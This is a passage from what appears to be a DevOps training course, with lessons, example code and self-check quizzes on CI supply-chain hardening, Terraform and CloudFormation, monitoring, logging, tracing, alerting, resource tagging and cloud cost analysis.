- uses: actions/checkout@<full-commit-sha>  # v5
```

```bash
trivy image --severity HIGH,CRITICAL shop:1.4.2
```

An **SBOM** is a list of everything inside a release. When the next big hole is announced, it answers "are we affected?" in minutes.

**Signing** an image, for example with Sigstore's `cosign`, proves that your pipeline built it. The cluster can then refuse anything unsigned. The **SLSA** framework describes levels to work towards.

## What could one bad package do?

When you run `npm ci`, packages may run their own install scripts. On a build machine, such a script could read environment variables, including your deployment key, and send them away. Reduce what it could reach:

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    permissions: { contents: read }
    steps:
      - uses: actions/checkout@v4      # in real use, pin to a full commit
        with: { persist-credentials: false }
      - run: npm ci --ignore-scripts
      - run: npm test
      - run: npm run build
      - uses: actions/upload-artifact@v4
        with: { name: site, path: dist }
  deploy:
    needs: build
    if: github.ref == 'refs/heads/main'
    environment: production
    runs-on: ubuntu-latest
    permissions: { id-token: write }
    steps:
      - uses: actions/download-artifact@v4
        with: { name: site, path: dist }
      - run: ./deploy-tool dist
```

The job that runs other people's code has **no** secrets. The job with access to production runs almost nothing. Some packages need their install scripts, so test this and allow only those.

## "Are we affected?"

A serious hole is announced in a library. With an SBOM for every release, you can answer in one line:

```bash
jq -r '.components[] | select(.name == "libwebp") | .version' sbom-*.json
```

Without it, somebody spends two days opening images one by one.

## Try it

Create an SBOM for a project with `npm sbom --sbom-format cyclonedx` and search it for a package you did not know you used. Then split a pipeline into a build job without secrets and a deploy job with few steps. List every person, program and package that can change what reaches production. Which entry surprised you?

? Why pin an action to a commit instead of a tag?
+ A tag can be moved to different code
- Commits are shorter
- Tags cost money
! A commit's id always means the same code.
? What is an SBOM?
+ A list of the components in a release
- A kind of server
- A payment form
! It tells you quickly whether a new hole affects you.
? What does signing an image prove?
+ Your pipeline built it and it was not changed
- It has no bugs
- It is small
! It proves origin, not quality.

# IaC Concepts & Benefits
**Infrastructure as code (IaC)** means describing servers, networks and databases in files instead of clicking in a web console.

Why it matters:

* **Repeatable**: test and production are built from the same files.
* **Reviewed**: changes go through a pull request.
* **History**: Git shows who changed what, when and why.
* **Recovery**: rebuild after a disaster by running it again.
* **Documentation**: the files show what really exists.

Two styles: **declarative** says *what* you want ("two servers"), and the tool works out the steps. Terraform and CloudFormation work this way. **Imperative** says *how*, step by step, as a shell script does.

A good tool is **idempotent**: run it twice, and the second time nothing changes, because everything is already as described.

**Drift** is when someone changes something by hand and reality no longer matches the files. Avoid it by agreeing on one rule: no manual changes in production. Run a regular check to catch it.

**Configuration tools** such as Ansible are related: they set up what is *inside* a machine.

Start with one small thing, such as a storage bucket. Automate the next one you need, not everything at once.

## Feeling the difference

Set up a storage bucket by hand in the console: choose a name, a region, encryption, versioning, block public access, add tags. Then do it again for a second environment, and compare the two after a week. In most groups, at least one setting differs, and nobody can say why.

In code, the second environment is the first one with a different name. The difference between them is a file you can read.

## Bringing order to something that already exists

Most teams do not begin from nothing. They have 60 things created by hand over five years.

1. **New things in code only**, starting today.
2. **Import the most important**, one at a time: write the code, import it, and run a plan. When the plan shows **no changes**, your code describes reality.
3. **Take away the right to change production by hand** for everyone, with an emergency account that raises an alarm when used.
4. **Check for drift every night** with a plan that should be empty.

Do not try to do all 60 in one month. Begin with the ones you would miss most if they vanished, such as the network and the database.

## Try it

Create something small by hand, such as a bucket or a virtual machine, and write down every choice you made. Then describe the same thing in code. Which choices had you forgotten? Change one setting by hand and let the tool find the drift. Finally, destroy it and rebuild it from the files, with a stopwatch.

? What does idempotent mean?
+ Running it again changes nothing if all is already right
- It runs only once
- It cannot fail
! The result is the same however often you run it.
? What is drift?
+ Real infrastructure no longer matches the code
- A slow network
- A type of server
! It usually comes from manual changes.
? Which style describes the wanted result rather than the steps?
+ Declarative
- Imperative
- Manual
! The tool works out how to get there.

# Terraform Basics
**Terraform** creates infrastructure at almost any provider from files ending in `.tf`. **OpenTofu** is an open-source version with nearly the same commands.

```hcl
terraform {
  required_providers {
    aws = { source = "hashicorp/aws", version = "~> 5.0" }
  }
}

provider "aws" {
  region = var.region
}

variable "region" {
  type    = string
  default = "eu-west-1"
}

resource "aws_s3_bucket" "receipts" {
  bucket = "evolve-receipts-demo"
  tags   = { project = "evolve", env = "dev" }
}

output "bucket_name" {
  value = aws_s3_bucket.receipts.bucket
}
```

The daily routine:

```bash
terraform init       # download providers
terraform fmt        # tidy the layout
terraform validate   # check for mistakes
terraform plan       # show what would change
terraform apply      # do it
terraform destroy    # remove everything
```

**Always read the plan.** `+` creates, `~` changes, `-` deletes, and `-/+` means **delete and create again**. On a database that last one means losing the data. Add `lifecycle { prevent_destroy = true }` to things you cannot lose.

Commit `.terraform.lock.hcl` so everyone uses the same provider versions. Do not commit the `.terraform` folder or state files.

## Reading a plan like a professional

```
  # aws_db_instance.orders must be replaced
-/+ resource "aws_db_instance" "orders" {
      ~ identifier = "orders" -> "shop-orders" # forces replacement
        # (42 unchanged attributes hidden)
    }

Plan: 1 to add, 0 to change, 1 to destroy.
```

Someone only wanted a tidier name. Terraform is about to delete the database and create an empty one. Two things warn you: `-/+` and "forces replacement". Read the last line of every plan first. If "destroy" is not 0, stop and find out why.

To make sure that you apply exactly what was reviewed, save it: `terraform plan -out=tfplan`, and later `terraform apply tfplan`.

## Many similar things without copying

```hcl
variable "buckets" {
  type = map(object({ versioning = bool }))
  default = {
    receipts = { versioning = true }
    exports  = { versioning = false }
  }
}

resource "aws_s3_bucket" "this" {
  for_each = var.buckets
  bucket   = "kora-${each.key}"
}

resource "aws_s3_bucket_versioning" "this" {
  for_each = { for name, b in var.buckets : name => b if b.versioning }
  bucket   = aws_s3_bucket.this[each.key].id
  versioning_configuration { status = "Enabled" }
}
```

Prefer `for_each` to `count`. With `count`, things are numbered, so removing the first from the list shifts all the others, and Terraform wants to rebuild them.

## Try it

Write a configuration that creates one bucket and run it, or use the `local_file` resource if you have no cloud account. Run `apply` a second time: what does it say? Change the name and read the plan without applying it. Then create three with `for_each`, remove the middle one and check that the other two are left alone.

? What does terraform plan do?
+ Shows what would change without changing it
- Deletes everything
- Creates the resources
! Read it before you apply.
? What does -/+ mean in a plan?
+ The resource will be deleted and created again
- Nothing will change
- A price increase
! On a database this can destroy data.
? Which file should be committed?
+ .terraform.lock.hcl
- terraform.tfstate
- The .terraform folder
! It keeps provider versions the same for everyone.

# State Management
Terraform remembers what it created in a **state** file. It links `aws_s3_bucket.receipts` in your code to the real bucket. Without it, Terraform would think nothing exists.

By default, state is a file on your computer. In a team that fails: two people have different versions, and one lost laptop loses the lot. Use a **remote backend**:

```hcl
terraform {
  backend "s3" {
    bucket       = "evolve-terraform-state"
    key          = "shop/prod.tfstate"
    region       = "eu-west-1"
    encrypt      = true
    use_lockfile = true
  }
}
```

**Locking** stops two people applying at once. (`use_lockfile` needs Terraform 1.10 or later; older set-ups use a DynamoDB table.)

State can contain **secrets in plain text**, such as database passwords. So encrypt it, limit who can read it, turn on versioning for recovery, and never commit it to Git.

Useful commands:

```bash
terraform state list
terraform import aws_s3_bucket.old my-old-bucket    # manage something that exists
terraform state mv aws_instance.a aws_instance.b    # after renaming
```

Never edit the file by hand. Keep separate states for development and production, and split large systems, so a mistake stays small.

## Renaming without destroying

You rename `aws_s3_bucket.this` to `aws_s3_bucket.receipts` in your code. Terraform sees one thing disappear and another arrive, and plans to destroy and create. Tell it that they are the same:

```hcl
moved {
  from = aws_s3_bucket.this
  to   = aws_s3_bucket.receipts
}
```

The plan now says "has moved", with nothing to destroy. Unlike `terraform state mv`, this is written in the code, is reviewed like everything else and works for each colleague and each environment.

There are blocks for the other cases as well: `import` to take over something that exists, and `removed` to stop managing something without deleting it.

## When things go wrong

* **"Error acquiring the state lock"**: somebody else is running it, or a run was interrupted. Ask first. Only if you are certain that nothing is running, use `terraform force-unlock <ID>`.
* **State file damaged or lost**: go back to an earlier version in the bucket. This is why you switched on versioning.
* **The plan wants to change something nobody touched**: someone did it by hand. Decide which is right, and change the code or undo it.
* **An apply failed halfway**: what was created is recorded. Fix the cause and apply again.

## Try it

Create something with Terraform, then rename it in the code and read the plan. Add the `moved` block and compare. Next, open the state file and look for anything you would not want a stranger to see. Finally, imagine that the file is gone: write the steps you would follow to get back to a clean plan for five resources.

? What does the state file do?
+ Links your code to the real resources
- Stores your notes
- Speeds up the internet
! Terraform uses it to work out what must change.
? Why use locking?
+ To stop two people changing things at the same time
- To hide the code
- To save money
! Two runs at once could damage the state.
? Why must state not go into Git?
+ It can contain secrets in plain text
- Git cannot store JSON
- It is too short
! Use an encrypted remote backend.

# Modular Infrastructure
A **module** is a reusable group of resources, like a function. You give it inputs and get outputs.

```hcl
module "shop_network" {
  source = "./modules/network"

  name       = "shop"
  cidr_block = "10.0.0.0/16"
  zones      = ["eu-west-1a", "eu-west-1b"]
}

resource "aws_instance" "app" {
  ami           = var.ami_id
  instance_type = "t3.micro"
  subnet_id     = module.shop_network.private_subnet_ids[0]
}
```

A module folder normally has `main.tf` (resources), `variables.tf` (inputs), `outputs.tf` and a `README`.

The benefits: a good pattern is written once, test and production stay alike, and others can use it without knowing every detail.

A common layout:

```
modules/network/
modules/database/
environments/dev/main.tf
environments/prod/main.tf
```

Each environment calls the same modules with different sizes.

Advice:

* **Fix versions** of shared modules, so an update cannot surprise you: `version = "5.8.1"`.
* Keep a module to one purpose.
* Do not wrap a single resource in a module; it only adds a layer.
* Avoid 40 inputs. If everything can be changed, it is not saving anyone effort.

The Terraform Registry offers ready ones. Read the code before you trust it with your account.

## A small module with sensible limits

```hcl
# modules/bucket/variables.tf
variable "name" {
  type = string
  validation {
    condition     = can(regex("^[a-z0-9-]{3,40}$", var.name))
    error_message = "Use 3 to 40 lower-case letters, digits or hyphens."
  }
}
variable "keep_versions" {
  type    = bool
  default = true
}

# modules/bucket/main.tf
resource "aws_s3_bucket" "this" { bucket = "kora-${var.name}" }

resource "aws_s3_bucket_public_access_block" "this" {
  bucket                  = aws_s3_bucket.this.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_s3_bucket_versioning" "this" {
  bucket = aws_s3_bucket.this.id
  versioning_configuration { status = var.keep_versions ? "Enabled" : "Suspended" }
}

# modules/bucket/outputs.tf
output "arn" { value = aws_s3_bucket.this.arn }
```

There is no input for "public". Anyone who uses the module gets a private bucket, and a person who really needs a public one has to talk to you. A good module does not only save typing. It makes the safe choice the easy one.

## When to write one

Wait until you have copied something **twice**. By the third time, you know which parts really vary. A module designed before the first use usually has the wrong inputs.

## Try it

Take two similar pieces of infrastructure and make a module from them. Use as few inputs as you can, and write a description for each. Add one validation and test it with a wrong value. Then use `moved` blocks so that the change to the module destroys nothing. Ask a colleague to use it with only the README: what did they ask?

? What is a module most like?
+ A function with inputs and outputs
- A password
- A log file
! You reuse it with different values.
? Why fix the version of a shared module?
+ So updates do not change your infrastructure unexpectedly
- Newer ones cost more
- Old ones are always better
! You choose when to upgrade.
? When is a module unnecessary?
+ When it wraps a single resource
- When used in three places
- When it builds a network
! It adds a layer without saving effort.

# CloudFormation Overview
**CloudFormation** is AWS's own tool for infrastructure as code. You write a **template** in YAML or JSON, and AWS creates a **stack** from it.

```yaml
AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Env:
    Type: String
    AllowedValues: [dev, prod]
Resources:
  Receipts:
    Type: AWS::S3::Bucket
    DeletionPolicy: Retain
    Properties:
      BucketName: !Sub "evolve-receipts-${Env}"
Outputs:
  BucketName:
    Value: !Ref Receipts
```

```bash
aws cloudformation deploy --template-file receipts.yml \
  --stack-name receipts-dev --parameter-overrides Env=dev
```

Compared with Terraform:

* AWS keeps the state, so there is no file to look after.
* If an update fails, it **rolls back** automatically.
* It works only with AWS; Terraform covers many providers.
* A **change set** plays the part of `terraform plan`.

`DeletionPolicy: Retain` keeps the bucket even if the stack is deleted. Use it for data.

**CDK** lets you write in TypeScript or Python and generates the template. **SAM** makes serverless apps shorter.

Azure has **Bicep** for the same purpose. Choose by your team: AWS only, either will do; several providers, Terraform.

## Looking before you change

```bash
aws cloudformation create-change-set --stack-name receipts-dev \
  --change-set-name add-tags --template-body file://receipts.yml \
  --parameters ParameterKey=Env,ParameterValue=dev
aws cloudformation describe-change-set --stack-name receipts-dev \
  --change-set-name add-tags \
  --query "Changes[].ResourceChange.{Action:Action,Id:LogicalResourceId,Replace:Replacement}" \
  --output table
```

`Replace: True` is the warning to look for. It is the same as Terraform's `-/+`. If it appears beside a database, stop.

You can also forbid it. A **stack policy** can refuse updates that would replace certain resources, and **termination protection** refuses to delete the stack.

## When an update fails

CloudFormation returns to the previous state, which is comfortable, but the reason is easy to miss. Read the events from the **first** failure, not the last: the later ones say only "cancelled", because of the first.

```bash
aws cloudformation describe-stack-events --stack-name receipts-dev \
  --query "StackEvents[?contains(ResourceStatus,'FAILED')].[Timestamp,LogicalResourceId,ResourceStatusReason]" \
  --output table
```

If the stack hangs in `UPDATE_ROLLBACK_FAILED`, something was changed by hand and could not be put back. Repair that item and then continue the rollback.

## Try it

Write a template with a bucket and an output. Check it with `cfn-lint` before you deploy it. Create a stack, change a tag through a change set, and then change the bucket's **name** and read what the change set says about replacement. Delete the stack: is the bucket still there, and why? Remember to remove it yourself.

? What is a CloudFormation stack?
+ The resources created from one template
- A pile of servers
- A type of database
! They are updated and deleted together.
? What happens if a stack update fails?
+ It rolls back to the previous state
- It deletes the account
- It leaves everything half done
! This is automatic by default.
? What does DeletionPolicy: Retain do?
+ Keeps the resource when the stack is deleted
- Deletes it faster
- Makes it free
! It protects important data.

# Metrics & Monitoring Tools
**Metrics** are numbers over time: requests per second, memory used, errors. They answer "is something wrong?"

Begin with the four **golden signals** for each service:

* **Latency**: how long requests take
* **Traffic**: how many there are
* **Errors**: how many fail
* **Saturation**: how full it is

For latency, use **percentiles**, not averages. A p95 of 800 ms means 95 percent of requests were faster and 5 percent slower. An average hides those unlucky people.

**Prometheus** collects metrics by visiting each service's `/metrics` page. **Grafana** draws them. In PromQL:

```
sum(rate(http_requests_total{status=~"5.."}[5m]))
  / sum(rate(http_requests_total[5m]))

histogram_quantile(0.95, sum by (le) (rate(http_request_duration_seconds_bucket[5m])))
```

The first is the share of errors, the second the p95.

Alternatives: CloudWatch (AWS), Datadog, New Relic.

Dashboards should answer a question quickly. Put the golden signals at the top and details below.

Avoid labels with endless values, such as user IDs. Each combination is stored as a separate series, and this **high cardinality** can bring Prometheus down.

Also check from **outside**, as a user would. Your server may feel fine while its domain name does not work.

## Adding metrics to an app

```python
import random, time
from prometheus_client import Counter, Histogram, start_http_server

REQUESTS = Counter("http_requests_total", "Requests", ["route", "status"])
SECONDS = Histogram("http_request_duration_seconds", "Duration", ["route"],
                    buckets=[.05, .1, .25, .5, 1, 2.5, 5])

def handle(route):
    with SECONDS.labels(route).time():
        time.sleep(random.uniform(0.02, 0.4))
        status = "500" if random.random() < 0.03 else "200"
    REQUESTS.labels(route, status).inc()

if __name__ == "__main__":
    start_http_server(8000)          # http://localhost:8000/metrics
    while True:
        handle("/checkout")
```

Open the page and refresh it. The counter only ever rises. That is why queries use `rate()`: the total since the start is not interesting, but the speed is.

Use the **route** (`/orders/:id`) as a label, and never the full address (`/orders/91827`). Otherwise, each order creates a new series.

## A goal instead of a feeling

"99.5 percent of checkouts succeed within a second, over 30 days." This is a **service level objective**. It allows 0.5 percent to go wrong: your **error budget**. With 200,000 checkouts a month, that is 1,000. If you have used 200, release bravely. If you have used 950, spend this week on stability. The number settles an argument that opinions cannot.

## Try it

Run the program, point Prometheus at it and draw three graphs in Grafana: requests a second, the share of errors and the p95. Change the 3 percent to 20 and see how quickly you would notice. Then write one objective for a service that matters to you. How many failures does it allow in a month, and who would have to agree?

? Which are the four golden signals?
+ Latency, traffic, errors and saturation
- CPU, price, colour and size
- Red, green, blue and yellow
! They describe the health of most services.
? What does a p95 of 800 ms mean?
+ 95 percent of requests took 800 ms or less
- Every request took 800 ms
- 95 requests failed
! The slowest 5 percent took longer.
? Why not use user ID as a metric label?
+ It creates a huge number of separate series
- IDs are secret in every case
- Labels must be colours
! Put such details in logs instead.

# Log Aggregation
**Logs** record what happened. With many containers that come and go, you cannot sign in to each, so send them all to one searchable place.

Common set-ups: **Loki** with Grafana; **Elasticsearch** or OpenSearch with Kibana; or cloud services such as CloudWatch Logs. A small agent on each machine, for example **Fluent Bit** or Grafana Alloy, collects and forwards them.

Write logs as **JSON**, one event per line, so you can filter by field:

```json
{"time":"2026-03-04T09:12:07Z","level":"error","service":"orders",
 "request_id":"8f3c","msg":"payment failed","reason":"timeout","ms":5003}
```

(In a real file this would be a single line.)

In containers, write to **standard output**, not to a file, and let the platform collect it.

Good practice:

* Use levels well: `error` means someone should look; `info` marks normal events; `debug` is usually off.
* Pass a **request ID** through every service, so one search shows the whole story.
* Use UTC for times.
* Never log passwords, tokens, card numbers or unnecessary personal data.

Logs can become the largest part of the bill. Set how long to keep each kind: perhaps 14 days for debugging and longer for security records where the law requires it.

## From complaint to cause in three queries

"Order 91827 was charged twice." In Loki, using LogQL:

```
{service="orders"} | json | order_id="91827"

{service=~"orders|payments"} | json | request_id="8f3c"

sum by (reason) (count_over_time({service="payments"} | json | level="error" [1h]))
```

The first finds the request. The second shows its entire journey: the payment service took 5,003 ms, the order service gave up after 5,000 and tried again. The third shows that it was not alone: 214 timeouts in the last hour. The cause is a time limit three milliseconds too short, and a retry without an idempotency key.

Note that `order_id` and `request_id` are **fields inside** the line. In Loki, do not make them labels. Labels should have few values, such as service, environment and level.

## Keeping private data out

Remove it where the log is written, because afterwards there are copies everywhere:

```python
import re
SECRET_KEYS = {"password", "token", "authorization", "card", "bvn"}

def clean(data):
    if isinstance(data, dict):
        return {k: "[hidden]" if k.lower() in SECRET_KEYS else clean(v) for k, v in data.items()}
    if isinstance(data, list):
        return [clean(v) for v in data]
    if isinstance(data, str):
        return re.sub(r"\b\d{13,19}\b", "[number hidden]", data)
    return data
```

## Try it

Let two small programs write JSON logs with a shared request ID, collect them and follow one request through both. Then search your logs for an email address, a phone number and the word "password". What do you find? Finally, calculate the size of one day's logs, multiply it by 30 and look up what your provider would charge.

? Why write logs as JSON?
+ So you can search and filter by field
- They look prettier
- They take no space
! Free text is much harder to query.
? What does a request ID allow?
+ Following one request across several services
- Signing in faster
- Deleting old logs
! One search shows the full path.
? Where should an app in a container write its logs?
+ To standard output
- To a file inside the container
- To an email
! Files inside vanish with the container.

# Tracing & Observability
**Observability** means being able to understand what is happening inside a system from the outside, including problems nobody predicted. It rests on three kinds of data:

* **Metrics**: is something wrong?
* **Traces**: where is it wrong?
* **Logs**: why?

A **trace** follows one request through every service. It is made of **spans**, each with a start and a length:

```
POST /checkout                1,240 ms
├─ auth.check                    15 ms
├─ orders.create                 80 ms
│  └─ INSERT orders              12 ms
└─ payment.charge             1,130 ms   ← here
```

One look shows where the time goes. Without it, three teams would each prove that their own part is fine.

**OpenTelemetry** is the open standard. You add its library once and can send data to Jaeger, Grafana Tempo, Datadog and others.

```bash
npm install @opentelemetry/api @opentelemetry/auto-instrumentations-node
OTEL_SERVICE_NAME=orders node --require @opentelemetry/auto-instrumentations-node/register server.js
```

This records web and database calls without changing your code. Each service passes on a `traceparent` header, which joins the spans together.

Keeping every trace is expensive. **Sample** a few percent, but keep all the errors and slow ones.

Put the trace ID in your logs, so you can jump from one to the other.

## Reading a trace for a pattern

```
GET /orders                         1,480 ms
├─ SELECT orders LIMIT 50               9 ms
├─ SELECT customers WHERE id=7         14 ms
├─ SELECT customers WHERE id=12        13 ms
├─ SELECT customers WHERE id=7         15 ms
├─ ... 46 more
└─ render                              38 ms
```

No single query is slow, so a "slow query" list would show nothing. The trace shows it at a glance: 50 small questions, one after another, where one would do. This is the **N+1** problem, and you find it by its shape: a long staircase of equal steps.

Other shapes worth knowing: one wide bar means one slow thing. A **gap** with no span means time spent in your own code or waiting for a connection, so add a span there. Many bars starting together are parallel work, and the longest one decides the total.

## Going from one signal to the next

An alert says that the error rate is up (metric). You open the graph and choose an example from the bad minute (trace). It shows that `payment.charge` failed. You open the logs with that trace's ID and read "certificate has expired". Four minutes, and no guessing. Without the shared ID, you would be comparing times in three different windows.

## Try it

Instrument an app that makes at least two database queries, and send the traces to Jaeger running in Docker. Create an N+1 problem on purpose and look at its shape. Fix it and compare the two. Then add a span of your own around a piece of business logic, with one useful attribute. What question can you now answer that you could not answer before?

? What does a trace show?
+ The path and timing of one request across services
- The number of visitors
- The price of each server
! It shows where the time was spent.
? What is OpenTelemetry?
+ An open standard for collecting telemetry
- A type of telescope
- A cloud provider
! You can change the tool that stores the data later.
? Which traces should you always keep when sampling?
+ Errors and slow requests
- The fastest ones
- Those from Mondays
! They are the ones you will need to study.

# OpenTelemetry
Every monitoring product used to need its own code in your app. **OpenTelemetry** is an open standard for producing traces, metrics and logs once and sending them to any tool that supports it.

* A **trace** follows one request through your services. Each step is a **span**, with a start, an end and details
* A **metric** is a number over time, such as requests per second
* A **log** is a message, which can carry the trace's id

Many libraries are covered automatically. In Python:

```bash
pip install opentelemetry-distro opentelemetry-exporter-otlp
opentelemetry-bootstrap -a install
OTEL_SERVICE_NAME=orders opentelemetry-instrument python app.py
```

Then add spans where your own logic matters:

```python
from opentelemetry import trace
tracer = trace.get_tracer("orders")

with tracer.start_as_current_span("check_stock") as span:
    span.set_attribute("items", len(items))
```

Data usually goes to a **Collector**, a small service that can filter, remove private values and forward to Grafana, Jaeger, Datadog or others. To change product, you change the Collector, not your code.

Keep every trace with an error and a small share of the rest. Storing everything is expensive.

## A collector that protects you

Your apps send everything to the Collector, which decides what happens next:

```yaml
receivers:
  otlp:
    protocols: { http: {}, grpc: {} }

processors:
  memory_limiter: { check_interval: 1s, limit_mib: 400 }
  attributes/private:
    actions:
      - { key: user.email, action: delete }
      - { key: http.request.header.authorization, action: delete }
  tail_sampling:
    decision_wait: 10s
    policies:
      - { name: errors, type: status_code, status_code: { status_codes: [ERROR] } }
      - { name: slow, type: latency, latency: { threshold_ms: 1000 } }
      - { name: some, type: probabilistic, probabilistic: { sampling_percentage: 5 } }
  batch: {}

exporters:
  otlphttp: { endpoint: "https://traces.example.com" }

service:
  pipelines:
    traces:
      receivers: [otlp]
      processors: [memory_limiter, attributes/private, tail_sampling, batch]
      exporters: [otlphttp]
```

`tail_sampling` waits until a trace is complete and then keeps it if it failed, was slow or belongs to the lucky 5 percent. (It is part of the "contrib" version of the Collector. With several Collectors, all the spans of one trace must reach the same one.)

## Names that match

Use the standard names, called **semantic conventions**: `http.request.method`, `db.system.name`, `service.name`. If one team writes `userId` and another `user_id`, nobody can search across both. Agree on a short list for your own ideas, such as `order.id`.

## Try it

Start a Collector that prints everything (the `debug` exporter) and send it traces from a small app. Add a private attribute in the app and remove it in the Collector. Then join two services and check that they appear in **one** trace. If they do not, look at the `traceparent` header: where did it get lost?

? What is the main gain of OpenTelemetry?
+ Add it once and send the data to any supporting tool
- It makes servers faster
- It replaces testing
! You are not tied to one vendor.
? What is a span?
+ One timed step inside a trace
- The width of a chart
- A full day of logs
! Spans together show where the time went.
? What does the Collector do?
+ Receives, filters and forwards the data
- Collects payments
- Writes your code
! It is a good place to remove private values.

# Alerting & Incident Response
An **alert** should mean: a person must act, now. If nobody needs to, it is a report.

Alert on **symptoms** people feel ("checkout is failing") rather than causes ("CPU is at 85 percent"). High CPU with happy users is not an emergency. Too many alerts cause **alert fatigue**, and the real one is missed.

```yaml
groups:
  - name: orders
    rules:
      - alert: OrdersHighErrorRate
        expr: |
          sum(rate(http_requests_total{job="orders",status=~"5.."}[5m]))
            / sum(rate(http_requests_total{job="orders"}[5m])) > 0.05
        for: 10m
        labels: { severity: page }
        annotations:
          summary: "More than 5% of order requests are failing"
          runbook: "https://wiki.example.com/runbooks/orders-errors"
```

`for: 10m` ignores short blips. The **runbook** says what to check first.

During an incident:

* **Say it openly** and give one person the lead.
* **Restore service first**: roll back, switch off the feature, add capacity. Find the cause later.
* **Keep people informed** at regular times, even with "still working on it".
* **Write notes** with times.

Afterwards hold a **blameless review**. Ask what made the mistake easy and which change would prevent it. Give each action an owner and a date.

Share on-call duty fairly, and count night calls as a problem to solve.

## A runbook that helps at 3 a.m.

```
OrdersHighErrorRate
Means   More than 5% of order requests have failed for 10 minutes.
        Customers cannot buy.
Look    1. Graph: <link>. Did it start with a release? <link to releases>
        2. Traces with errors: <link>. Which step fails?
Do      A release in the last hour?     Roll back: ./scripts/rollback.sh orders
        payment.charge is failing?      Provider status: <link>.
                                        Switch on "pay later": flag PAY_LATER
        The database is full?           See the runbook "database connections"
Call    After 20 minutes without progress: Musa, then Halima
Last    Used on 4 March. It was an expired certificate.
```

A tired person can follow this. "Investigate the cause and take appropriate measures" helps nobody.

## Tuning alerts with a table

Once a month, list every alert from the past weeks:

```
Alert              Fired   Someone acted   Decision
HighErrorRate      3       3               keep
DiskAlmostFull     9       2               warn at 85% by message, no phone call
CPUOver80          41      0               delete
CertificateSoon    1       1               keep; warn 21 days ahead
```

Forty-one calls with no action are not harmless. They teach people not to look.

## Try it

Write a runbook in this form for the most likely failure of a system you know. Ask someone who has never worked on it to follow it while you play the failing system. Where did they hesitate? Then write a review, without blame, of a real mistake from your life or work: the timeline, what made it easy, and one change that would prevent it.

? Which is the better alert?
+ Checkout requests are failing
- CPU is at 85 percent
- A new user signed up
! It describes harm to users.
? What comes first during an incident?
+ Restoring the service
- Finding who made the mistake
- Writing the final report
! Rolling back is often the quickest way.
? What is a blameless review for?
+ Improving the system so it is less likely to happen again
- Choosing who to punish
- Hiding the event
! People share facts when they are not afraid.

# Tagging & Resource Organization
A **tag** is a name and value attached to a resource, such as `env = prod`. Without tags, a bill with 900 lines says nothing about who should act.

Start with a small required set:

* `project`: what is it for?
* `env`: dev, staging or prod
* `owner`: a **team**, not a person who may leave
* `managed-by`: terraform or manual

Agree on the exact spelling. `Prod`, `prod` and `production` are three different values to a computer.

Let code do it. In Terraform, once for everything:

```hcl
provider "aws" {
  region = "eu-west-1"
  default_tags {
    tags = {
      project    = "shop"
      env        = "prod"
      owner      = "team-payments"
      managed-by = "terraform"
    }
  }
}
```

To appear in AWS cost reports, tags must also be **activated** in the billing settings, and they do not apply to the past.

Above tags come **accounts** (AWS), **subscriptions** (Azure) or **projects** (Google). Separate production from development at this level. It limits the harm of a mistake and makes both access and costs clear.

Use names that show the purpose: `shop-prod-orders-db`. Do not put secrets or personal data in names or tags, since many people and tools can see them.

## Making tags something you can rely on

A rule that nobody checks fades within weeks. Refuse untagged things before they exist, in Terraform:

```hcl
variable "tags" {
  type = map(string)
  validation {
    condition     = alltrue([for k in ["project", "env", "owner"] : contains(keys(var.tags), k)])
    error_message = "The tags project, env and owner are required."
  }
  validation {
    condition     = contains(["dev", "staging", "prod"], lookup(var.tags, "env", ""))
    error_message = "env must be dev, staging or prod."
  }
}
```

And find what already exists without an owner:

```bash
aws resourcegroupstaggingapi get-resources \
  --query "ResourceTagMappingList[?!(Tags[?Key=='owner'])].ResourceARN" --output text
```

This service lists only resources that have, or once had, tags. For things that were never tagged, use AWS Config or Resource Explorer.

## Spending an afternoon on old resources

For each unknown item, ask in the team's channel, "Does anyone know `test-server-2`?" and wait a few days. Then **stop** it rather than deleting it. If nobody complains in two weeks, take a snapshot and delete it. This is known as the scream test. It is not elegant, but it is safe, because stopping can be undone.

## Try it

Write a tagging rule for an organisation you know, on half a page: which tags, which values, who checks it and what happens to things without an owner. Then list ten resources in an account, or ten shared folders if you have no account, and tag them. How many needed a conversation before you knew whom they belonged to?

? What is the best value for an owner tag?
+ A team
- A person's private phone number
- "admin"
! People leave; teams stay.
? Why agree on exact tag values?
+ prod and Production count as different values
- Tags cost money per letter
- Only numbers are allowed
! Mixed spelling splits the reports.
? What separates production from development most strongly?
+ Different accounts or projects
- Different colours
- A comment in the code
! A mistake in one cannot touch the other.

# Cost Management Tools
In the cloud, anyone who can create a server can spend money. So costs need watching like any other measure.

Each provider has tools: **AWS Cost Explorer**, **Microsoft Cost Management** and **Google Cloud Billing** reports. They group spending by service, day, project and tag. For Kubernetes, **OpenCost** divides the bill by namespace. **Infracost** shows the price of a Terraform change in the pull request, before it is built.

Where the money usually goes:

* **Compute**: machines that run all the time.
* **Databases**: often larger than needed.
* **Storage**: old backups, disks attached to nothing.
* **Data transfer**: egress to the internet and between zones. Easy to overlook.
* **Logs and monitoring**.

Look for what **changed**, rather than only at the total. Sort by the largest increase since last month.

Ways to pay: **on demand** (flexible, dearest), **commitments** of one or three years (much cheaper for steady use) and **spot** machines (cheapest, but can be taken back at short notice; good for jobs that can restart).

Use the provider's **pricing calculator** before building. Work out the cost for one customer or one order; it tells you whether growth will help or hurt.

## Looking for what changed

```python
import pandas as pd

bill = pd.DataFrame([
    ["EC2", 410, 418], ["RDS", 260, 262], ["S3", 45, 47],
    ["NAT gateway", 38, 190], ["CloudWatch logs", 30, 96], ["Lambda", 5, 4],
], columns=["service", "april", "may"])

bill["change"] = bill["may"] - bill["april"]
bill["percent"] = (bill["change"] / bill["april"] * 100).round()
print(bill.sort_values("change", ascending=False).to_string(index=False))
print("total:", bill["april"].sum(), "->", bill["may"].sum())
```

EC2 is the largest line, and hardly moved. The NAT gateway went from $38 to $190. Something is sending a lot of data out: perhaps a job that now downloads the same files each hour. Logs tripled at the same time, so look for a release that both turned on debug messages and began to repeat work.

If you had started with "EC2 is our biggest cost", you would have spent the week on the wrong thing. (The figures are invented.)

## Estimating before you build

Work out one order: 6 requests, 3 database queries, 40 KB of answers, 2 KB of logs, one email. Multiply by the number of orders you expect, then by ten. Which line grows fastest? That is the part of the design to think about now, while changing it costs nothing.

## Try it

